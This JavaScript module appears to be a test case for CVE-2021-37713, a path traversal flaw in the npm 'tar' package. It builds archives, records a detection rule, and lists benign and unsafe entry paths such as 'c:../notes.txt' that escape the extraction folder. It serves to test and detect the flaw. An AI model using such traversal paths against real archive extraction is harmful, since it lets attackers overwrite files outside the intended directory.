// tar: a drive-relative entry path such as 'c:../x' passes the '..' check and resolves outside cwd.
import tar from 'tar';

const CWD = 'c:/extract';

// A ustar archive of empty files (or directories, for paths ending in '/'), checksums left out.
function archive(paths) {
  const encoder = new TextEncoder();
  const bytes = new Uint8Array(512 * (paths.length + 2));
  paths.forEach((path, i) => {
    const header = bytes.subarray(i * 512, (i + 1) * 512);
    header.set(encoder.encode(path).subarray(0, 100), 0);
    header.set(encoder.encode('00000000000'), 124);
    header[156] = path.endsWith('/') ? 0x35 : 0x30;
  });
  return bytes;
}

export default {
  ghsa: 'GHSA-5955-9wpr-37jh',
  cve: 'CVE-2021-37713',
  package: 'tar',
  version: '6.1.0',
  affected: '>= 6.0.0, < 6.1.9',
  class: 'Path traversal (arbitrary file write)',
  target: 'lib/unpack.js Unpack[CHECKPATH](entry)',
  // The fix rejects an entry whose first path part is a drive letter followed by '..'.
  rule: {
    probe: {
      package: 'tar',
      versions: '< 4.4.18 || >= 5.0.0 < 5.0.10 || >= 6.0.0 < 6.1.9',
      file: 'lib/unpack.js',
      function: 'Unpack.[CHECKPATH]',
      fingerprint: 'd822ef64',
    },
    check: {
      all: [
        { on: 'this.preservePaths', type: 'falsy' },
        { on: 'arg:0.path', type: 'regex', value: '/^[A-Za-z]:\\.\\.(?:[\\\\/]|$)/' },
      ],
    },
  },
  run: (input) => {
    const warnings = [];
    const unpack = tar.x({ cwd: CWD, onwarn: (code, message) => warnings.push(`${code}: ${message}`) });
    unpack.end(archive(input));
    const escaped = unpack.written.filter((w) => !w.path.toLowerCase().startsWith(`${CWD}/`)).map((w) => w.path);
    return { written: unpack.written, warnings, escaped };
  },
  shows: (observed) => observed.result?.escaped?.length > 0,
  benign: [['dir/', 'dir/file.txt'], ['c:inside.txt', 'C:/extract/abs.txt', 'docs\\readme.txt']],
  unsafe: [['dir/file.txt', 'c:../notes.txt'], ['d:..\\notes.txt']],
};
